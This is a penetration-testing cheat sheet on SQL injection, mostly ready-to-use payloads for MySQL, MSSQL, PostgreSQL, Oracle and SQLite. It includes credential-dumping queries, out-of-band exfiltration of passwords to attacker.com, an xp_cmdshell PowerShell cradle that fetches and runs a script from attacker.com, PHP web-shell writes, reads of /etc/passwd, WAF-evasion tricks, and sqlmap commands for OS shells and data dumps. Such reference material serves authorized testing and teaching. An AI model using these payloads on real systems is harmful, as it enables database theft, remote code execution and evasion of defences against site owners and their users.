# SQL Injection (SQLi)

> **OWASP Mapping:** WSTG-INPV-05 — Testing for SQL Injection
> **OWASP Top 10:** A03:2021 — Injection
> **CWE:** CWE-89
> **Detection Risk:** High
> **Impact Risk:** Critical

---

## Strategic Overview

SQL Injection remains one of the most dangerous and prevalent web application vulnerabilities despite decades of awareness. It occurs when user-supplied input is incorporated into SQL queries without proper sanitization or parameterization. The persistence of SQLi stems from legacy codebases, ORM misuse, dynamic query construction in stored procedures, and developers concatenating strings into queries rather than using prepared statements.

A successful SQLi attack can lead to complete database compromise, authentication bypass, data exfiltration, data manipulation, and in many cases remote code execution on the underlying operating system. The attack surface includes any input that reaches a SQL query: form fields, URL parameters, cookies, HTTP headers (User-Agent, Referer, X-Forwarded-For), and JSON/XML body parameters.

## Technical Deep-Dive

### Detection Methodology

#### Initial Probing

Start by injecting diagnostic characters and observing responses:

```
# Single quote test — triggers syntax error if vulnerable
'

# Double quote test
"

# Comment sequences
-- -
#
/**/

# Boolean condition tests
' OR '1'='1
' OR '1'='2
" OR "1"="1

# Arithmetic tests (context-dependent)
' OR 1=1--
' AND 1=1--
' AND 1=2--

# Time delay tests (confirm injection even without visible output)
'; WAITFOR DELAY '0:0:5'--          (MSSQL)
' OR SLEEP(5)--                     (MySQL)
'; SELECT pg_sleep(5)--             (PostgreSQL)
' OR 1=1 AND SLEEP(5)--            (MySQL inline)

# Error triggering
' AND 1=CONVERT(int,(SELECT @@version))--   (MSSQL)
' AND extractvalue(1,concat(0x7e,version()))-- (MySQL)
```

Compare response length, content, status codes, and timing between true and false conditions. A difference confirms injectable parameters.

#### Identifying Injection Context

Determine where input lands in the query:

| Context | Example Query | Escape Method |
|---------|--------------|---------------|
| String (single quote) | `WHERE name='INPUT'` | `' payload --` |
| String (double quote) | `WHERE name="INPUT"` | `" payload --` |
| Numeric | `WHERE id=INPUT` | `1 payload --` |
| Column/table name | `ORDER BY INPUT` | No quotes needed |
| LIKE clause | `WHERE name LIKE '%INPUT%'` | `%' payload --` |
| IN clause | `WHERE id IN (INPUT)` | `1) payload --` |

### Union-Based SQLi

Union-based injection extracts data by appending a UNION SELECT to the original query, combining results into the response.

#### Step 1: Determine Column Count

```
# ORDER BY method — increment until error
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--    <-- error here means 2 columns

# UNION SELECT NULL method — add NULLs until no error
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--    <-- success means 3 columns
```

#### Step 2: Find Displayable Columns

```
# Replace NULLs one at a time with string values
' UNION SELECT 'test1','test2','test3'--

# Look for which position appears in the response
```

#### Step 3: Extract Data

```sql
-- MySQL: Database enumeration
' UNION SELECT schema_name,NULL,NULL FROM information_schema.schemata--
' UNION SELECT table_name,NULL,NULL FROM information_schema.tables WHERE table_schema='target_db'--
' UNION SELECT column_name,data_type,NULL FROM information_schema.columns WHERE table_name='users'--
' UNION SELECT username,password,NULL FROM users--

-- MSSQL
' UNION SELECT name,NULL,NULL FROM sysdatabases--
' UNION SELECT name,NULL,NULL FROM sysobjects WHERE xtype='U'--
' UNION SELECT name,NULL,NULL FROM syscolumns WHERE id=OBJECT_ID('users')--

-- PostgreSQL
' UNION SELECT datname,NULL,NULL FROM pg_database--
' UNION SELECT tablename,NULL,NULL FROM pg_tables WHERE schemaname='public'--
' UNION SELECT column_name,data_type,NULL FROM information_schema.columns WHERE table_name='users'--

-- Oracle (requires FROM dual and no trailing comment)
' UNION SELECT table_name,NULL FROM all_tables WHERE ROWNUM<=10--
' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='USERS'--

-- Concatenate multiple columns into one
' UNION SELECT username||':'||password,NULL FROM users--              (PostgreSQL/Oracle)
' UNION SELECT CONCAT(username,':',password),NULL FROM users--       (MySQL)
' UNION SELECT username+':'+password,NULL FROM users--               (MSSQL)
```

### Error-Based SQLi

Extract data through verbose database error messages.

```sql
-- MSSQL: CONVERT/CAST errors
' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--
' AND 1=CONVERT(int,(SELECT TOP 1 username FROM users))--

-- MySQL: extractvalue / updatexml
' AND extractvalue(1,concat(0x7e,(SELECT version()),0x7e))--
' AND updatexml(1,concat(0x7e,(SELECT user()),0x7e),1)--
' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT version()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--

-- PostgreSQL: CAST errors
' AND 1=CAST((SELECT version()) AS int)--
' AND 1=CAST((SELECT table_name FROM information_schema.tables LIMIT 1) AS int)--

-- Oracle: utl_inaddr / XMLType
' AND 1=utl_inaddr.get_host_address((SELECT user FROM dual))--
' AND 1=(SELECT UPPER(XMLType(CHR(60)||'a'||(SELECT user FROM dual))) FROM dual)--
```

### Blind Boolean-Based SQLi

When no data is directly returned, infer information from true/false response differences.

```sql
-- Determine database version character by character
' AND SUBSTRING(@@version,1,1)='M'--         (MSSQL)
' AND SUBSTRING(version(),1,1)='5'--          (MySQL)

-- Binary search for efficiency
' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>64--
' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>96--
' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>112--
-- Continue narrowing until exact character found

-- Determine string length first
' AND LENGTH((SELECT password FROM users LIMIT 1))=32--    (MySQL/PostgreSQL)
' AND LEN((SELECT TOP 1 password FROM users))=32--         (MSSQL)

-- MySQL specific
' AND (SELECT SUBSTRING(password,1,1) FROM users LIMIT 1)='a'--

-- PostgreSQL specific
' AND (SELECT SUBSTRING(password,1,1) FROM users LIMIT 1)='a'--
```

### Blind Time-Based SQLi

When responses are identical regardless of query result, use conditional time delays.

```sql
-- MySQL
' AND IF(1=1,SLEEP(5),0)--
' AND IF(SUBSTRING(@@version,1,1)='5',SLEEP(5),0)--
' AND IF((SELECT SUBSTRING(password,1,1) FROM users LIMIT 1)='a',SLEEP(5),0)--

-- MSSQL
'; IF (1=1) WAITFOR DELAY '0:0:5'--
'; IF (SUBSTRING((SELECT TOP 1 username FROM users),1,1)='a') WAITFOR DELAY '0:0:5'--

-- PostgreSQL
'; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--
' AND (SELECT CASE WHEN SUBSTRING(version(),1,1)='P' THEN pg_sleep(5) ELSE pg_sleep(0) END)='1'--

-- Oracle
' AND CASE WHEN (1=1) THEN DBMS_PIPE.RECEIVE_MESSAGE('a',5) ELSE 0 END=1--

-- SQLite
' AND CASE WHEN 1=1 THEN LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(100000000)))) ELSE 0 END--
```

### Second-Order SQLi

Occurs when user input is stored safely but later incorporated into a SQL query in a different context without sanitization.

**Classic scenario:**
1. Register username: `admin'--`
2. Application stores it safely via parameterized INSERT
3. Password change function loads username from database and builds query:
   ```sql
   UPDATE users SET password='newpass' WHERE username='admin'--'
   ```
4. This updates the admin password instead

**Testing methodology:**
- Register accounts with SQLi payloads in all profile fields
- Trigger every feature that reads and reuses stored data (reports, exports, admin panels, search)
- Monitor for errors or behavioral changes in unrelated functionality

### Out-of-Band (OOB) SQLi

Exfiltrate data through DNS or HTTP requests initiated by the database server. Requires the database to have network access.

```sql
-- MSSQL: xp_dirtree (DNS)
'; DECLARE @q VARCHAR(1024); SET @q='\\'+((SELECT TOP 1 username FROM users))+'.attacker.com\share'; EXEC master..xp_dirtree @q--

-- MSSQL: xp_fileexist
'; DECLARE @q VARCHAR(1024); SET @q='\\'+((SELECT TOP 1 password FROM users))+'.attacker.com\share'; EXEC master..xp_fileexist @q--

-- MySQL: LOAD_FILE (DNS on Windows)
' UNION SELECT LOAD_FILE(CONCAT('\\\\',(SELECT password FROM users LIMIT 1),'.attacker.com\\share'))--

-- Oracle: UTL_HTTP
' UNION SELECT UTL_HTTP.REQUEST('http://attacker.com/'||(SELECT user FROM dual)) FROM dual--

-- Oracle: UTL_INADDR
' AND 1=UTL_INADDR.GET_HOST_ADDRESS((SELECT user FROM dual)||'.attacker.com')--

-- PostgreSQL: COPY TO / dblink
'; COPY (SELECT username||':'||password FROM users) TO PROGRAM 'curl http://attacker.com/?d='||result--
```

Use Burp Collaborator or interactsh to catch OOB callbacks.

### Stacked Queries and OS Command Execution

```sql
-- MSSQL: Enable and use xp_cmdshell
'; EXEC sp_configure 'show advanced options',1; RECONFIGURE;--
'; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;--
'; EXEC xp_cmdshell 'whoami'--
'; EXEC xp_cmdshell 'powershell -c "IEX(New-Object Net.WebClient).DownloadString(''http://attacker.com/shell.ps1'')"'--

-- MySQL: Write web shell
' UNION SELECT '<?php system($_GET["cmd"]); ?>' INTO OUTFILE '/var/www/html/shell.php'--
' UNION SELECT '<?php system($_GET["cmd"]); ?>' INTO DUMPFILE '/var/www/html/shell.php'--

-- PostgreSQL: Command execution
'; CREATE TABLE cmd_exec(cmd_output text);--
'; COPY cmd_exec FROM PROGRAM 'id';--
'; SELECT * FROM cmd_exec;--

-- PostgreSQL: Large object for file read/write
'; SELECT lo_import('/etc/passwd');--
'; SELECT lo_get(LOID);--
```

### Database-Specific Syntax Differences

| Feature | MySQL | MSSQL | PostgreSQL | Oracle | SQLite |
|---------|-------|-------|------------|--------|--------|
| String concat | `CONCAT(a,b)` | `a+b` | `a\|\|b` | `a\|\|b` | `a\|\|b` |
| Substring | `SUBSTRING(s,1,1)` | `SUBSTRING(s,1,1)` | `SUBSTRING(s,1,1)` | `SUBSTR(s,1,1)` | `SUBSTR(s,1,1)` |
| Current user | `user()` | `SYSTEM_USER` | `current_user` | `USER` (from dual) | N/A |
| Version | `version()` | `@@version` | `version()` | `SELECT banner FROM v$version` | `sqlite_version()` |
| If/then | `IF(c,t,f)` | `IIF(c,t,f)` | `CASE WHEN c THEN t ELSE f END` | `CASE WHEN...` | `CASE WHEN...` |
| Time delay | `SLEEP(5)` | `WAITFOR DELAY '0:0:5'` | `pg_sleep(5)` | `DBMS_PIPE.RECEIVE_MESSAGE('a',5)` | Heavy computation |
| Comment | `-- ` or `#` | `-- ` | `-- ` | `-- ` | `-- ` |
| Limit rows | `LIMIT N` | `TOP N` | `LIMIT N` | `ROWNUM<=N` | `LIMIT N` |
| Stacked queries | Yes (some drivers) | Yes | Yes | Yes (PL/SQL) | Yes |
| Read file | `LOAD_FILE()` | `OPENROWSET` | `pg_read_file()` | `UTL_FILE` | N/A |

### WAF Bypass Techniques

```sql
-- Case variation
' uNiOn SeLeCt username,password FROM users--

-- Inline comments (MySQL specific)
' UN/**/ION SEL/**/ECT username,password FR/**/OM users--
'/*!50000UNION*//*!50000SELECT*/ username,password FROM users--

-- URL encoding
%27%20UNION%20SELECT%20username%2Cpassword%20FROM%20users--

-- Double URL encoding
%2527%2520UNION%2520SELECT%2520...

-- Whitespace alternatives
' UNION%09SELECT%0Ausername,password%0DFROM%0Busers--
'UNION(SELECT(username),(password)FROM(users))--

-- String concatenation to avoid keyword detection
' UNION SELECT CONCAT('us','ername'),password FROM users--
' UNION SELECT CHR(65)||CHR(66),NULL FROM dual--    (Oracle)

-- No-space techniques
'OR'1'='1'
'UNION(SELECT(1),(2),(3))

-- Alternative to UNION
' OR 1=1 ORDER BY 1 DESC LIMIT 1 OFFSET 0--

-- Hex encoding (MySQL)
' UNION SELECT 0x61646D696E,NULL--

-- Null byte injection
%00' UNION SELECT username,password FROM users--

-- JSON-based (modern WAF bypass)
' UNION SELECT JSON_OBJECT('a',username,'b',password) FROM users--
```

### Tooling

#### sqlmap — Comprehensive Usage

```bash
# Basic detection
sqlmap -u "http://target.com/page?id=1" --batch

# Specify injection point in POST data
sqlmap -u "http://target.com/login" --data="username=admin&password=test" -p username --batch

# Cookie-based injection
sqlmap -u "http://target.com/page" --cookie="session=abc; id=1*" --batch

# Header injection (mark with *)
sqlmap -u "http://target.com/page" --headers="X-Forwarded-For: 127.0.0.1*" --batch

# From Burp request file
sqlmap -r request.txt --batch

# Control detection depth
sqlmap -r request.txt --level=5 --risk=3 --batch
# --level: 1-5 (higher tests more parameters including cookies/headers)
# --risk: 1-3 (higher uses more aggressive/potentially destructive payloads)

# Specify technique
sqlmap -r request.txt --technique=BEUSTQ --batch
# B=Boolean, E=Error, U=Union, S=Stacked, T=Time, Q=Inline queries

# Tamper scripts for WAF bypass
sqlmap -r request.txt --tamper=space2comment,between,randomcase --batch

# Common tamper scripts:
# space2comment     - Replace spaces with /**/
# between           - Replace > with NOT BETWEEN 0 AND
# randomcase        - Random case for keywords
# charencode        - URL-encode all characters
# equaltolike       - Replace = with LIKE
# base64encode      - Base64 encode payloads
# space2mssqlblank  - Replace spaces with MSSQL whitespace alternatives

# Database enumeration
sqlmap -r request.txt --dbs --batch                          # List databases
sqlmap -r request.txt -D targetdb --tables --batch           # List tables
sqlmap -r request.txt -D targetdb -T users --columns --batch # List columns
sqlmap -r request.txt -D targetdb -T users --dump --batch    # Dump data

# OS-level access
sqlmap -r request.txt --os-shell --batch                     # Interactive OS shell
sqlmap -r request.txt --os-pwn --batch                       # Meterpreter/VNC
sqlmap -r request.txt --file-read="/etc/passwd" --batch      # Read server files
sqlmap -r request.txt --file-write="shell.php" --file-dest="/var/www/html/shell.php" --batch

# Performance tuning
sqlmap -r request.txt --threads=10 --time-sec=2 --batch

# Proxy through Burp
sqlmap -r request.txt --proxy="http://127.0.0.1:8080" --batch

# Second-order SQLi
sqlmap -r request.txt --second-url="http://target.com/profile" --batch
```

#### ghauri

```bash
# Basic usage (alternative to sqlmap with better blind injection)
ghauri -u "http://target.com/page?id=1" --batch
ghauri -r request.txt --batch --dbs
ghauri -r request.txt -D db -T users --dump --batch
```

#### Burp Suite Integration

- **Scanner:** Passive and active scan rules detect SQLi via error pattern matching and response comparison
- **Repeater:** Manual payload crafting and response analysis
- **Intruder:** Automate blind extraction with character-by-character payloads using Cluster Bomb attack type
- **SQLiPy extension:** Integrates sqlmap directly into Burp Suite
- **Logger++:** Filter requests/responses to identify injection points across browsing history

## Detection & Mitigation Awareness

**Detection indicators testers should know about:**
- WAFs monitoring for SQL keywords (UNION, SELECT, INSERT, UPDATE, DELETE, DROP)
- IDS/IPS rules matching common SQLi patterns (single quotes, comment sequences, OR 1=1)
- Database audit logging capturing unusual queries
- Application-level query logging detecting malformed or slow queries
- Anomaly detection on response sizes (Union-based produces larger responses)

**Evasion considerations:**
- Use time-based techniques when Union/Error approaches trigger alerts
- Tamper scripts help evade signature-based WAFs
- Chunked transfer encoding can bypass some WAF inspection
- HTTP/2 downgrade can bypass WAFs that only inspect HTTP/1.1

## Cross-References

- [WAF and Encoding Bypass](../13-waf-and-filter-evasion/encoding-bypass.md) — WAF bypass techniques for injection payloads
- [Path Traversal](../08-server-side-attacks/path-traversal.md) — File read via SQLi INTO OUTFILE and LFI chaining
- [NoSQL Injection](nosql-injection.md) — Non-relational database injection techniques
- [Mutation and Generation Fuzzing](../../16-fuzzing-methodology/mutation-and-generation-fuzzing.md) -- Mutation and generation-based fuzzing for injection discovery

## References

- OWASP Testing Guide: WSTG-INPV-05 - Testing for SQL Injection
- PortSwigger Web Security Academy: SQL Injection
- sqlmap documentation: https://sqlmap.org
- PayloadsAllTheThings: SQL Injection
- PentestMonkey SQL Injection Cheat Sheets (MySQL, MSSQL, PostgreSQL, Oracle)
